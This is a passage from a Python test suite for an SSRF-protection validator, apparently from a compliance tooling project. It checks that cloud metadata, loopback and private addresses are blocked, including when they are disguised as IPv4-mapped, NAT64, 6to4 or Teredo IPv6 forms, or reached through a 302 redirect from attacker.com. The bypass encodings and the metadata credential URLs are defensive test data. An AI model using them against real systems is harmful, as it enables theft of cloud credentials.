        validator.validate_url('https://example.com/path')


@pytest.mark.parametrize('block_private_ips', [False, True])
@pytest.mark.parametrize('resolved_ip', ['100.100.100.200', '::ffff:100.100.100.200'])
def test_url_validator_blocks_dns_to_alibaba_metadata(monkeypatch, block_private_ips: bool, resolved_ip: str) -> None:
    """Test that a hostname resolving to the Alibaba metadata IP (in CGNAT range) is blocked."""

    def mock_getaddrinfo(hostname, port):
        family = socket.AF_INET6 if ':' in resolved_ip else socket.AF_INET
        return [(family, socket.SOCK_STREAM, 6, '', (resolved_ip, 443))]

    monkeypatch.setattr(socket, 'getaddrinfo', mock_getaddrinfo)

    validator = URLSecurityValidator(block_private_ips=block_private_ips)
    with pytest.raises(TrestleError, match=r'100\.100\.100\.200/32'):
        validator.validate_url('https://attacker.example/p.json')


def test_url_validator_allows_other_cgnat_addresses(monkeypatch) -> None:
    """Test that only the metadata IP is blocked, not the whole CGNAT range."""

    def mock_getaddrinfo(hostname, port):
        return [(socket.AF_INET, socket.SOCK_STREAM, 6, '', ('100.64.0.1', 443))]

    monkeypatch.setattr(socket, 'getaddrinfo', mock_getaddrinfo)

    URLSecurityValidator().validate_url('https://example.com/p.json')


@pytest.mark.parametrize(
    'url,expected_port,expected_warning',
    [
        ('https://example.com:8443/catalog.json', 8443, True),
        ('sftp://example.com:2222/catalog.json', 2222, True),
        ('https://example.com:443/catalog.json', 443, False),
        ('https://example.com/catalog.json', None, False),
        ('sftp://example.com:22/catalog.json', 22, False),
        ('sftp://example.com/catalog.json', None, False),
    ],
)
def test_url_validator_non_standard_ports(
    monkeypatch, caplog: pytest.LogCaptureFixture, url: str, expected_port: Optional[int], expected_warning: bool
) -> None:
    """Test that non-standard ports on HTTPS and SFTP URLs log a warning and do not raise."""

    def mock_getaddrinfo(hostname, port):
        return [(socket.AF_INET, socket.SOCK_STREAM, 6, '', ('93.184.216.34', port or 443))]

    monkeypatch.setattr(socket, 'getaddrinfo', mock_getaddrinfo)

    caplog.clear()
    URLSecurityValidator().validate_url(url)

    if expected_warning:
        assert f'Non-standard port {expected_port} detected in URL {url}' in caplog.text
    else:
        assert 'Non-standard port' not in caplog.text


class TestSSRFBypassVulnerabilities:
    """Test fixes for SSRF bypass vulnerabilities (GHSA-h47f-gmjp-m7rr)."""

    def test_blocks_ipv4_mapped_ipv6_cloud_metadata(self, tmp_path: pathlib.Path, monkeypatch) -> None:
        """Test that IPv4-mapped IPv6 cloud metadata addresses are blocked."""
        test_utils.ensure_trestle_config_dir(tmp_path)

        # Mock DNS resolution to return IPv4-mapped IPv6 address
        def mock_getaddrinfo(hostname, port):
            # Return ::ffff:169.254.169.254 (IPv4-mapped IPv6 for AWS metadata)
            return [(socket.AF_INET6, socket.SOCK_STREAM, 6, '', ('::ffff:169.254.169.254', 443, 0, 0))]

        monkeypatch.setattr(socket, 'getaddrinfo', mock_getaddrinfo)

        # Should block IPv4-mapped IPv6 cloud metadata address
        # The metadata endpoint check catches it first with "cloud metadata endpoints" message
        with pytest.raises(TrestleError, match='cloud metadata endpoints'):
            HTTPSFetcher(tmp_path, 'https://[::ffff:169.254.169.254]/latest/meta-data/')

    def test_blocks_ipv4_mapped_ipv6_loopback(self, tmp_path: pathlib.Path, monkeypatch) -> None:
        """Test that IPv4-mapped IPv6 loopback addresses are blocked."""
        test_utils.ensure_trestle_config_dir(tmp_path)

        # Mock DNS resolution to return IPv4-mapped IPv6 loopback
        def mock_getaddrinfo(hostname, port):
            # Return ::ffff:127.0.0.1 (IPv4-mapped IPv6 for loopback)
            return [(socket.AF_INET6, socket.SOCK_STREAM, 6, '', ('::ffff:127.0.0.1', 443, 0, 0))]

        monkeypatch.setattr(socket, 'getaddrinfo', mock_getaddrinfo)

        # Should block IPv4-mapped IPv6 loopback
        with pytest.raises(TrestleError, match='127.0.0.0/8'):
            HTTPSFetcher(tmp_path, 'https://[::ffff:127.0.0.1]/admin')

    def test_blocks_ipv4_mapped_ipv6_rfc1918(self, tmp_path: pathlib.Path, monkeypatch) -> None:
        """Test that IPv4-mapped IPv6 RFC 1918 addresses are blocked when configured."""
        test_utils.ensure_trestle_config_dir(tmp_path)
        monkeypatch.setenv('TRESTLE_BLOCK_PRIVATE_IPS', 'true')

        # Mock DNS resolution to return IPv4-mapped IPv6 private address
        def mock_getaddrinfo(hostname, port):
            # Return ::ffff:10.0.0.1 (IPv4-mapped IPv6 for RFC 1918)
            return [(socket.AF_INET6, socket.SOCK_STREAM, 6, '', ('::ffff:10.0.0.1', 443, 0, 0))]

        monkeypatch.setattr(socket, 'getaddrinfo', mock_getaddrinfo)

        # Should block IPv4-mapped IPv6 private address when TRESTLE_BLOCK_PRIVATE_IPS is set
        with pytest.raises(TrestleError, match='10.0.0.0/8'):
            HTTPSFetcher(tmp_path, 'https://[::ffff:10.0.0.1]/admin')

    def test_blocks_zero_address_ipv4(self, tmp_path: pathlib.Path, monkeypatch) -> None:
        """Test that 0.0.0.0 is blocked (reaches localhost on Linux)."""
        test_utils.ensure_trestle_config_dir(tmp_path)

        # Mock DNS resolution to return 0.0.0.0
        def mock_getaddrinfo(hostname, port):
            return [(socket.AF_INET, socket.SOCK_STREAM, 6, '', ('0.0.0.0', 443))]

        monkeypatch.setattr(socket, 'getaddrinfo', mock_getaddrinfo)

        # Should block 0.0.0.0
        with pytest.raises(TrestleError, match='0.0.0.0/8'):
            HTTPSFetcher(tmp_path, 'https://0.0.0.0/admin')

    def test_blocks_zero_address_ipv6(self, tmp_path: pathlib.Path, monkeypatch) -> None:
        """Test that :: (IPv6 unspecified) is blocked."""
        test_utils.ensure_trestle_config_dir(tmp_path)

        # Mock DNS resolution to return ::
        def mock_getaddrinfo(hostname, port):
            return [(socket.AF_INET6, socket.SOCK_STREAM, 6, '', ('::', 443, 0, 0))]

        monkeypatch.setattr(socket, 'getaddrinfo', mock_getaddrinfo)

        # Should block ::
        with pytest.raises(TrestleError, match='::/128'):
            HTTPSFetcher(tmp_path, 'https://[::]/admin')

    def test_metadata_endpoint_canonicalization(self) -> None:
        """Test that metadata endpoint check canonicalizes IPv4-mapped IPv6 addresses.

        Note: This test directly calls a private method (_check_metadata_endpoints) to verify
        the canonicalization logic in isolation. While this creates coupling to implementation
        details, it's necessary to test this specific security-critical path without requiring
        full DNS resolution setup.
        """
        from trestle.core.remote.security import URLSecurityValidator

        validator = URLSecurityValidator()

        # Test that bracketed IPv4-mapped IPv6 literal is canonicalized and blocked
        with pytest.raises(TrestleError, match='cloud metadata endpoints'):
            # This should be canonicalized to 169.254.169.254 and blocked
            validator._check_metadata_endpoints('::ffff:169.254.169.254')

    def test_canonicalize_ip_method(self) -> None:
        """Test the _canonicalize_ip method directly."""
        import ipaddress
        from trestle.core.remote.security import URLSecurityValidator

        validator = URLSecurityValidator()

        # Test IPv4-mapped IPv6 canonicalization
        ipv6_mapped = ipaddress.ip_address('::ffff:169.254.169.254')
        canonical = validator._canonicalize_ip(ipv6_mapped)
        assert isinstance(canonical, ipaddress.IPv4Address)
        assert str(canonical) == '169.254.169.254'

        # Test regular IPv6 is unchanged
        ipv6_regular = ipaddress.ip_address('2001:db8::1')
        canonical = validator._canonicalize_ip(ipv6_regular)
        assert isinstance(canonical, ipaddress.IPv6Address)
        assert str(canonical) == '2001:db8::1'

        # Test IPv4 is unchanged
        ipv4 = ipaddress.ip_address('192.0.2.1')
        canonical = validator._canonicalize_ip(ipv4)
        assert isinstance(canonical, ipaddress.IPv4Address)
        assert str(canonical) == '192.0.2.1'

    def test_version_check_prevents_type_error(self, tmp_path: pathlib.Path, monkeypatch) -> None:
        """Test that version checking prevents TypeError when comparing IPv4 and IPv6."""
        test_utils.ensure_trestle_config_dir(tmp_path)

        # Mock DNS to return both IPv4 and IPv6 addresses
        def mock_getaddrinfo(hostname, port):
            return [
                (socket.AF_INET, socket.SOCK_STREAM, 6, '', ('127.0.0.1', 443)),
                (socket.AF_INET6, socket.SOCK_STREAM, 6, '', ('::1', 443, 0, 0)),
            ]

        monkeypatch.setattr(socket, 'getaddrinfo', mock_getaddrinfo)

        # Should block both without TypeError
        with pytest.raises(TrestleError, match='127.0.0.0/8|::1/128'):
            HTTPSFetcher(tmp_path, 'https://localhost/admin')

    def test_sftp_blocks_ipv4_mapped_ipv6_cloud_metadata(self, tmp_path: pathlib.Path, monkeypatch) -> None:
        """Test that SFTPFetcher also blocks IPv4-mapped IPv6 cloud metadata."""
        test_utils.ensure_trestle_config_dir(tmp_path)

        # Mock DNS resolution to return IPv4-mapped IPv6 address
        def mock_getaddrinfo(hostname, port):
            return [(socket.AF_INET6, socket.SOCK_STREAM, 6, '', ('::ffff:169.254.169.254', 22, 0, 0))]

        monkeypatch.setattr(socket, 'getaddrinfo', mock_getaddrinfo)

        # Should block IPv4-mapped IPv6 cloud metadata address
        # The metadata endpoint check catches it first with "cloud metadata endpoints" message
        with pytest.raises(TrestleError, match='cloud metadata endpoints'):
            SFTPFetcher(tmp_path, 'sftp://[::ffff:169.254.169.254]/data')

    def test_sftp_blocks_zero_address(self, tmp_path: pathlib.Path, monkeypatch) -> None:
        """Test that SFTPFetcher blocks 0.0.0.0."""
        test_utils.ensure_trestle_config_dir(tmp_path)

        # Mock DNS resolution to return 0.0.0.0
        def mock_getaddrinfo(hostname, port):
            return [(socket.AF_INET, socket.SOCK_STREAM, 6, '', ('0.0.0.0', 22))]

        monkeypatch.setattr(socket, 'getaddrinfo', mock_getaddrinfo)

        # Should block 0.0.0.0
        with pytest.raises(TrestleError, match='0.0.0.0/8'):
            SFTPFetcher(tmp_path, 'sftp://0.0.0.0/data')

    def test_sftp_blocks_ipv4_mapped_ipv6_rfc1918(self, tmp_path: pathlib.Path, monkeypatch) -> None:
        """Test that SFTPFetcher blocks IPv4-mapped IPv6 RFC 1918 addresses when configured.

        This mirrors test_blocks_ipv4_mapped_ipv6_rfc1918 for SFTP to ensure BYPASS-4
        from the advisory is covered for both HTTPSFetcher and SFTPFetcher.
        """
        test_utils.ensure_trestle_config_dir(tmp_path)
        monkeypatch.setenv('TRESTLE_BLOCK_PRIVATE_IPS', 'true')

        # Mock DNS resolution to return IPv4-mapped IPv6 private address
        def mock_getaddrinfo(hostname, port):
            # Return ::ffff:10.0.0.1 (IPv4-mapped IPv6 for RFC 1918)
            return [(socket.AF_INET6, socket.SOCK_STREAM, 6, '', ('::ffff:10.0.0.1', 22, 0, 0))]

        monkeypatch.setattr(socket, 'getaddrinfo', mock_getaddrinfo)

        # Should block IPv4-mapped IPv6 private address when TRESTLE_BLOCK_PRIVATE_IPS is set
        with pytest.raises(TrestleError, match='10.0.0.0/8'):
            SFTPFetcher(tmp_path, 'sftp://[::ffff:10.0.0.1]/data')

    def test_multiple_ipv4_mapped_addresses(self, tmp_path: pathlib.Path, monkeypatch) -> None:
        """Test handling of multiple IPv4-mapped IPv6 addresses in DNS response."""
        test_utils.ensure_trestle_config_dir(tmp_path)

        # Mock DNS to return multiple IPv4-mapped IPv6 addresses
        def mock_getaddrinfo(hostname, port):
            return [
                (socket.AF_INET6, socket.SOCK_STREAM, 6, '', ('::ffff:169.254.169.254', 443, 0, 0)),
                (socket.AF_INET6, socket.SOCK_STREAM, 6, '', ('::ffff:127.0.0.1', 443, 0, 0)),
            ]

        monkeypatch.setattr(socket, 'getaddrinfo', mock_getaddrinfo)

        # Should block on first blocked address (169.254.0.0/16)
        # Using | pattern for robustness - either network match indicates proper blocking
        with pytest.raises(TrestleError, match='169.254.0.0/16|127.0.0.0/8'):
            HTTPSFetcher(tmp_path, 'https://evil.example.com/data')


class _Redirect302Response:
    """Minimal response stub that simulates an external host returning a 302 redirect."""

    def __init__(self, location: str) -> None:
        self.status_code = 302
        self.headers = {'Location': location}
        self.closed = False

    def close(self) -> None:
        self.closed = True


class TestHttpsRedirectSsrfBypass:
    """Regression tests for redirect-based SSRF bypass in HTTPSFetcher.

    Attack chain:
      1. Attacker supplies an OSCAL profile with import.href = "https://attacker.com/redir"
      2. attacker.com/redir returns HTTP 302 → http://169.254.169.254/latest/meta-data/...
      3. Victim runs trestle author profile-resolve (drives Import.process → FetcherFactory →
         HTTPSFetcher._do_fetch)
      4. Without the fix: fetcher followed the redirect and wrote IMDS credentials to cache.
      5. With the fix (allow_redirects=False): fetcher raises TrestleError on the 302 and
         nothing is written to cache.

    Each test below targets one step of the attack chain.
    """

    def _mock_attacker_dns(self, monkeypatch) -> None:
        """Make attacker.com resolve to a benign public IP so URL validation passes."""

        def _getaddrinfo(hostname: str, port) -> List:
            # 93.184.216.34 is example.com — a real, publicly routable, non-sensitive IP.
            return [(socket.AF_INET, socket.SOCK_STREAM, 6, '', ('93.184.216.34', 443))]

        monkeypatch.setattr(socket, 'getaddrinfo', _getaddrinfo)

    def test_redirect_to_link_local_is_rejected_at_fetcher_layer(self, tmp_path: pathlib.Path, monkeypatch) -> None:
        """HTTPSFetcher rejects a 302 response and does not write anything to cache.

        Verifies the lowest-level fix: allow_redirects=False causes requests.get() to surface
        the 302 status code, which _do_fetch() then rejects with TrestleError before any data
        can be written to the cache directory.
        """
        test_utils.ensure_trestle_config_dir(tmp_path)
        self._mock_attacker_dns(monkeypatch)

        redirect_response = _Redirect302Response(
            'http://169.254.169.254/latest/meta-data/iam/security-credentials/MyRole'
        )
        monkeypatch.setattr(cache.requests, 'get', lambda *args, **kwargs: redirect_response)

        fetcher = HTTPSFetcher(tmp_path, 'https://attacker.com/redir')
        cache_file = fetcher._cached_object_path

        with pytest.raises(TrestleError, match='GET returned code 302'):
            fetcher._do_fetch()

        # The cache file must not exist — no data was written before the error.
        assert not cache_file.exists(), 'Cache file written despite 302 redirect — SSRF protection failed'

    def test_redirect_rejected_through_profile_import_chain(self, tmp_path: pathlib.Path, monkeypatch) -> None:
        """Full chain: Import.process() → FetcherFactory → HTTPSFetcher._do_fetch rejects 302.

        The attacker controls import.href in an OSCAL profile; processing it via the profile
        resolver pipeline calls FetcherFactory.get_fetcher then fetcher.get_oscal(), which
        internally calls _do_fetch().  The redirect must be rejected before any bytes reach
        the cache.  This exercises the entry point at _import.py:104.
        """
        test_utils.ensure_trestle_config_dir(tmp_path)
        self._mock_attacker_dns(monkeypatch)

        redirect_response = _Redirect302Response(
            'http://169.254.169.254/latest/meta-data/iam/security-credentials/MyRole'
        )
        monkeypatch.setattr(cache.requests, 'get', lambda *args, **kwargs: redirect_response)

        # OSCAL profile with import.href pointing at attacker-controlled URL.
        malicious_import = prof.Import1(href='https://attacker.com/redir', include_all={})

        # process() calls FetcherFactory.get_fetcher then get_oscal().
        import_filter = Import(trestle_root=tmp_path, import_=malicious_import, uuid_chain=[])

        # The generator is lazy; we must iterate to trigger the fetch.
        with pytest.raises(TrestleError, match='GET returned code 302'):
            list(import_filter.process())

        # Confirm nothing was written to cache.
        cache_dir = tmp_path / '.trestle' / 'cache'
        written_files = list(cache_dir.rglob('*')) if cache_dir.exists() else []
        data_files = [f for f in written_files if f.is_file()]
        assert data_files == [], f'Cache files written despite redirect: {data_files} — SSRF protection failed'

    def test_requests_get_called_with_allow_redirects_false(self, tmp_path: pathlib.Path, monkeypatch) -> None:
        """requests.get is always called with allow_redirects=False.

        Independently verifies the fix primitive: the keyword argument that prevents redirect
        following is actually forwarded to the underlying HTTP library on every fetch.
        """
        test_utils.ensure_trestle_config_dir(tmp_path)
        self._mock_attacker_dns(monkeypatch)

        captured: dict = {}

        def _fake_get(url: str, **kwargs) -> _Redirect302Response:
            captured.update(kwargs)
            return _Redirect302Response('http://169.254.169.254/latest/meta-data/')

        monkeypatch.setattr(cache.requests, 'get', _fake_get)

        fetcher = HTTPSFetcher(tmp_path, 'https://attacker.com/redir')
        with pytest.raises(TrestleError, match='GET returned code 302'):
            fetcher._do_fetch()

        assert captured.get('allow_redirects') is False, (
            'allow_redirects was not set to False — redirect SSRF bypass is possible'
        )


class TestIPv6TransitionFormSSRFBypass:
    """Regression tests for CVE-2026-114511 / GHSA-jj4m-34f2-rwc9.

    Verifies that _canonicalize_ip unwraps NAT64, 6to4, Teredo and
    IPv4-compatible addresses so that the SSRF blocklist is not bypassed.
    """

    # ------------------------------------------------------------------ helpers

    def _make_validator(self, block_private: bool = True) -> URLSecurityValidator:
        return URLSecurityValidator(block_private_ips=block_private)

    def _assert_blocked(self, monkeypatch, addr: str, expected_match: str, block_private: bool = True) -> None:
        """Resolve *addr* from DNS and assert validate_url raises TrestleError."""

        def mock_getaddrinfo(hostname, port):
            family = socket.AF_INET6 if ':' in addr else socket.AF_INET
            return [(family, socket.SOCK_STREAM, 6, '', (addr, 443, 0, 0))]

        monkeypatch.setattr(socket, 'getaddrinfo', mock_getaddrinfo)
        validator = self._make_validator(block_private)
        with pytest.raises(TrestleError, match=expected_match):
            validator.validate_url('https://example.com/x')

    # ------------------------------------------------------------------ _canonicalize_ip unit tests

    def test_canonicalize_nat64_loopback(self) -> None:
        """NAT64 64:ff9b::7f00:1 embeds 127.0.0.1."""
        import ipaddress as _ip

        v = URLSecurityValidator()
        result = v._canonicalize_ip(_ip.ip_address('64:ff9b::7f00:1'))
        assert isinstance(result, _ip.IPv4Address)
        assert str(result) == '127.0.0.1'

    def test_canonicalize_nat64_metadata(self) -> None:
        """NAT64 64:ff9b::a9fe:a9fe embeds 169.254.169.254."""
        import ipaddress as _ip

        v = URLSecurityValidator()
        result = v._canonicalize_ip(_ip.ip_address('64:ff9b::a9fe:a9fe'))
        assert isinstance(result, _ip.IPv4Address)
        assert str(result) == '169.254.169.254'

    def test_canonicalize_nat64_rfc1918(self) -> None:
        """NAT64 64:ff9b::a00:1 embeds 10.0.0.1."""
        import ipaddress as _ip

        v = URLSecurityValidator()
        result = v._canonicalize_ip(_ip.ip_address('64:ff9b::a00:1'))
        assert isinstance(result, _ip.IPv4Address)
        assert str(result) == '10.0.0.1'

    def test_canonicalize_nat64_local_use_prefix_64(self) -> None:
        """Local-use NAT64 64:ff9b:1:0:a:0:100:0 (/64 prefix) embeds 10.0.0.1."""
        import ipaddress as _ip

        v = URLSecurityValidator()
        candidates = v._canonicalize_ips(_ip.ip_address('64:ff9b:1:0:a:0:100:0'))
        candidate_strs = [str(c) for c in candidates]
        assert '10.0.0.1' in candidate_strs

    def test_canonicalize_nat64_local_use_prefix_48(self) -> None:
        """Local-use NAT64 64:ff9b:1:a00:0:100:: (/48 prefix) embeds 10.0.0.1."""
        import ipaddress as _ip

        v = URLSecurityValidator()
        candidates = v._canonicalize_ips(_ip.ip_address('64:ff9b:1:a00:0:100::'))
        candidate_strs = [str(c) for c in candidates]
        assert '10.0.0.1' in candidate_strs

    def test_canonicalize_nat64_local_use_prefix_56(self) -> None:
        """Local-use NAT64 64:ff9b:1:a:0:1:: (/56 prefix) embeds 10.0.0.1."""
        import ipaddress as _ip

        v = URLSecurityValidator()
        candidates = v._canonicalize_ips(_ip.ip_address('64:ff9b:1:a:0:1::'))
        candidate_strs = [str(c) for c in candidates]
        assert '10.0.0.1' in candidate_strs

    def test_canonicalize_nat64_local_use_prefix_96(self) -> None:
        """Local-use NAT64 64:ff9b:1::a00:1 (/96 prefix) embeds 10.0.0.1."""
        import ipaddress as _ip

        v = URLSecurityValidator()
        candidates = v._canonicalize_ips(_ip.ip_address('64:ff9b:1::a00:1'))
        candidate_strs = [str(c) for c in candidates]
        assert '10.0.0.1' in candidate_strs

    def test_canonicalize_nat64_local_use_nonzero_reserved_bits(self) -> None:
        """Local-use NAT64 extracts /64 (10.0.0.1) even with non-zero u-octet and suffix bytes."""
        import ipaddress as _ip

        v = URLSecurityValidator()
        # 64:ff9b:1:0:10a:0:101:101 has u-octet = 0x01 and suffix = 0x01010101
        candidates = v._canonicalize_ips(_ip.ip_address('64:ff9b:1:0:10a:0:101:101'))
        candidate_strs = [str(c) for c in candidates]
        assert '10.0.0.1' in candidate_strs
        assert '1.1.1.1' in candidate_strs

    def test_canonicalize_ipv4_compatible_loopback(self) -> None:
        """IPv4-compatible ::7f00:1 embeds 127.0.0.1."""
        import ipaddress as _ip

        v = URLSecurityValidator()
        result = v._canonicalize_ip(_ip.ip_address('::7f00:1'))
        assert isinstance(result, _ip.IPv4Address)
        assert str(result) == '127.0.0.1'

    def test_canonicalize_ipv4_compatible_metadata(self) -> None:
        """IPv4-compatible ::a9fe:a9fe embeds 169.254.169.254."""
        import ipaddress as _ip

        v = URLSecurityValidator()
        result = v._canonicalize_ip(_ip.ip_address('::a9fe:a9fe'))
        assert isinstance(result, _ip.IPv4Address)
        assert str(result) == '169.254.169.254'

    def test_canonicalize_6to4_loopback(self) -> None:
        """6to4 2002:7f00:1::1 embeds 127.0.0.1."""
        import ipaddress as _ip

        v = URLSecurityValidator()
        result = v._canonicalize_ip(_ip.ip_address('2002:7f00:1::1'))
        assert isinstance(result, _ip.IPv4Address)
        assert str(result) == '127.0.0.1'

    def test_canonicalize_6to4_metadata(self) -> None:
        """6to4 2002:a9fe:a9fe::1 embeds 169.254.169.254."""
        import ipaddress as _ip

        v = URLSecurityValidator()
        result = v._canonicalize_ip(_ip.ip_address('2002:a9fe:a9fe::1'))
        assert isinstance(result, _ip.IPv4Address)
        assert str(result) == '169.254.169.254'

    def test_canonicalize_teredo_loopback(self) -> None:
        """Teredo 2001:0:0:0:0:0:80ff:fffe has client 127.0.0.1 (bit-inverted 0x7f000001)."""
        import ipaddress as _ip

        v = URLSecurityValidator()
        result = v._canonicalize_ip(_ip.ip_address('2001:0:0:0:0:0:80ff:fffe'))
        assert isinstance(result, _ip.IPv4Address)
        assert str(result) == '127.0.0.1'

    def test_canonicalize_teredo_metadata(self) -> None:
        """Teredo 2001:0:0:0:0:0:5601:5601 has client 169.254.169.254."""
        import ipaddress as _ip

        v = URLSecurityValidator()
        result = v._canonicalize_ip(_ip.ip_address('2001:0:0:0:0:0:5601:5601'))
        assert isinstance(result, _ip.IPv4Address)
        assert str(result) == '169.254.169.254'

    def test_canonicalize_plain_ipv6_unchanged(self) -> None:
        """A regular IPv6 address that is not a transition form passes through unchanged."""
        import ipaddress as _ip

        v = URLSecurityValidator()
        addr = _ip.ip_address('2001:db8::1')
        assert v._canonicalize_ip(addr) is addr

    def test_canonicalize_ipv4_unchanged(self) -> None:
        """An IPv4 address passes through unchanged."""
        import ipaddress as _ip

        v = URLSecurityValidator()
        addr = _ip.ip_address('10.0.0.1')
        assert v._canonicalize_ip(addr) is addr

    @pytest.mark.parametrize(
        'addr, expected',
        [
            ('::ffff:0:7f00:1', '127.0.0.1'),
            ('::ffff:0:a9fe:a9fe', '169.254.169.254'),
            ('::ffff:0:a00:5', '10.0.0.5'),
            ('::ffff:0:808:808', '8.8.8.8'),
        ],
    )
    def test_canonicalize_ipv4_translated(self, addr: str, expected: str) -> None:
        """IPv4-translated ::ffff:0:0:0/96 (RFC 2765) unwraps to its embedded IPv4 address."""
        import ipaddress as _ip

        v = URLSecurityValidator()
        result = v._canonicalize_ip(_ip.ip_address(addr))
        assert isinstance(result, _ip.IPv4Address)
        assert str(result) == expected

    # ------------------------------------------------------------------ end-to-end blocklist checks (DNS-level)

    def test_nat64_loopback_blocked_via_dns(self, monkeypatch) -> None:
        """NAT64 address embedding 127.0.0.1 must be blocked by the SSRF filter."""
        self._assert_blocked(monkeypatch, '64:ff9b::7f00:1', r'127\.0\.0\.0/8')

    def test_nat64_metadata_blocked_via_dns(self, monkeypatch) -> None:
        """NAT64 address embedding 169.254.169.254 must be blocked."""
        self._assert_blocked(monkeypatch, '64:ff9b::a9fe:a9fe', r'169\.254\.0\.0/16')

    def test_nat64_rfc1918_blocked_via_dns(self, monkeypatch) -> None:
        """NAT64 address embedding 10.0.0.1 must be blocked when block_private_ips=True."""
        self._assert_blocked(monkeypatch, '64:ff9b::a00:1', r'10\.0\.0\.0/8', block_private=True)

    def test_ipv4_compatible_loopback_blocked_via_dns(self, monkeypatch) -> None:
        """IPv4-compatible address embedding 127.0.0.1 must be blocked."""
        self._assert_blocked(monkeypatch, '::7f00:1', r'127\.0\.0\.0/8')

    def test_ipv4_compatible_metadata_blocked_via_dns(self, monkeypatch) -> None:
        """IPv4-compatible address embedding 169.254.169.254 must be blocked."""
        self._assert_blocked(monkeypatch, '::a9fe:a9fe', r'169\.254\.0\.0/16')

    def test_6to4_loopback_blocked_via_dns(self, monkeypatch) -> None:
        """6to4 address embedding 127.0.0.1 must be blocked."""
        self._assert_blocked(monkeypatch, '2002:7f00:1::1', r'127\.0\.0\.0/8')

    def test_6to4_metadata_blocked_via_dns(self, monkeypatch) -> None:
        """6to4 address embedding 169.254.169.254 must be blocked."""
        self._assert_blocked(monkeypatch, '2002:a9fe:a9fe::1', r'169\.254\.0\.0/16')

    def test_ipv4_translated_loopback_blocked_via_dns(self, monkeypatch) -> None:
        """IPv4-translated address embedding 127.0.0.1 must be blocked."""
        self._assert_blocked(monkeypatch, '::ffff:0:7f00:1', r'127\.0\.0\.0/8')

    def test_ipv4_translated_metadata_blocked_via_dns(self, monkeypatch) -> None:
        """IPv4-translated address embedding 169.254.169.254 must be blocked."""
        self._assert_blocked(monkeypatch, '::ffff:0:a9fe:a9fe', r'169\.254\.0\.0/16')

    def test_ipv4_translated_rfc1918_blocked_via_dns(self, monkeypatch) -> None:
        """IPv4-translated address embedding 10.0.0.5 must be blocked when block_private_ips=True."""
        self._assert_blocked(monkeypatch, '::ffff:0:a00:5', r'10\.0\.0\.0/8', block_private=True)

    def test_teredo_loopback_blocked_via_dns(self, monkeypatch) -> None:
        """Teredo address with client 127.0.0.1 must be blocked."""
        self._assert_blocked(monkeypatch, '2001:0:0:0:0:0:80ff:fffe', r'127\.0\.0\.0/8')

    def test_teredo_metadata_blocked_via_dns(self, monkeypatch) -> None:
        """Teredo address with client 169.254.169.254 must be blocked."""
        self._assert_blocked(monkeypatch, '2001:0:0:0:0:0:5601:5601', r'169\.254\.0\.0/16')

    def test_nat64_local_use_rfc1918_blocked_via_dns(self, monkeypatch) -> None:
        """Local-use NAT64 /64 address embedding 10.0.0.1 must be blocked when block_private_ips=True."""
        self._assert_blocked(monkeypatch, '64:ff9b:1:0:a:0:100:0', r'0\.0\.0\.0/8|10\.0\.0\.0/8', block_private=True)

    def test_nat64_local_use_nonzero_reserved_bits_blocked_via_dns(self, monkeypatch) -> None:
        """Local-use NAT64 with non-zero reserved bits (64:ff9b:1:0:10a:0:101:101) blocked when block_private_ips=True."""
        self._assert_blocked(
            monkeypatch, '64:ff9b:1:0:10a:0:101:101', r'0\.0\.0\.0/8|10\.0\.0\.0/8', block_private=True
        )

    def test_nat64_local_use_loopback_blocked_via_dns(self, monkeypatch) -> None:
        """Local-use NAT64 /64 address embedding 127.0.0.1 must be blocked."""
        self._assert_blocked(monkeypatch, '64:ff9b:1:0:7f:0:100:0', r'0\.0\.0\.0/8|127\.0\.0\.0/8')

    # ------------------------------------------------------------------ URL-literal hostname checks

    def test_nat64_metadata_literal_url_blocked(self) -> None:
        """https://[64:ff9b::a9fe:a9fe]/x must be caught by _check_metadata_endpoints."""
        v = URLSecurityValidator()
        with pytest.raises(TrestleError, match='cloud metadata endpoints'):
            v._check_metadata_endpoints('64:ff9b::a9fe:a9fe')

    def test_ipv4_compatible_metadata_literal_url_blocked(self) -> None:
        """IPv4-compatible literal embedding 169.254.169.254 blocked by metadata check."""
        v = URLSecurityValidator()
        with pytest.raises(TrestleError, match='cloud metadata endpoints'):
            v._check_metadata_endpoints('::a9fe:a9fe')

    def test_6to4_metadata_literal_url_blocked(self) -> None:
        """6to4 literal embedding 169.254.169.254 blocked by metadata check."""
        v = URLSecurityValidator()
        with pytest.raises(TrestleError, match='cloud metadata endpoints'):
            v._check_metadata_endpoints('2002:a9fe:a9fe::1')

    def test_teredo_metadata_literal_url_blocked(self) -> None:
        """Teredo literal with client 169.254.169.254 blocked by metadata check."""
        v = URLSecurityValidator()
        with pytest.raises(TrestleError, match='cloud metadata endpoints'):
            v._check_metadata_endpoints('2001:0:0:0:0:0:5601:5601')

    def test_nat64_local_use_metadata_literal_url_blocked(self) -> None:
        """Local-use NAT64 /64 literal embedding 169.254.169.254 blocked by metadata check."""
        v = URLSecurityValidator()
        with pytest.raises(TrestleError, match='cloud metadata endpoints'):
            v._check_metadata_endpoints('64:ff9b:1:0:a9:fea9:fe00:0')

    def test_ipv4_translated_metadata_literal_url_blocked(self) -> None:
        """IPv4-translated literal embedding 169.254.169.254 blocked by metadata check."""
        v = URLSecurityValidator()
        with pytest.raises(TrestleError, match='cloud metadata endpoints'):
            v._check_metadata_endpoints('::ffff:0:a9fe:a9fe')

    @pytest.mark.parametrize(
        'addr, pattern',
        [
            ('::ffff:0:7f00:1', r'127\.0\.0\.0/8'),
            ('::ffff:0:a9fe:a9fe', 'cloud metadata endpoints'),
            ('::ffff:0:a00:5', r'10\.0\.0\.0/8'),
        ],
    )
    @pytest.mark.parametrize('block_private', [False, True])
    def test_ipv4_translated_literal_url_blocked(self, addr: str, pattern: str, block_private: bool) -> None:
        """https://[::ffff:0:x:y]/ embedding loopback, metadata or RFC 1918 IPv4 must be blocked."""
        if addr == '::ffff:0:a00:5' and not block_private:
            pytest.skip('RFC 1918 is only blocked when block_private_ips=True')
        v = URLSecurityValidator(block_private_ips=block_private)
        with pytest.raises(TrestleError, match=pattern):
            v.validate_url(f'https://[{addr}]/x')

    def test_nat64_local_use_literal_url_blocked_tier2(self) -> None:
        """https://[64:ff9b:1:0:a:0:100:0]/x blocked when block_private_ips=True."""
        v = URLSecurityValidator(block_private_ips=True)
        with pytest.raises(TrestleError, match=r'10\.0\.0\.0/8|0\.0\.0\.0/8'):
            v.validate_url('https://[64:ff9b:1:0:a:0:100:0]/x')

    def test_nat64_local_use_nonzero_reserved_bits_literal_url_blocked_tier2(self) -> None:
        """https://[64:ff9b:1:0:10a:0:101:101]/x blocked when block_private_ips=True."""
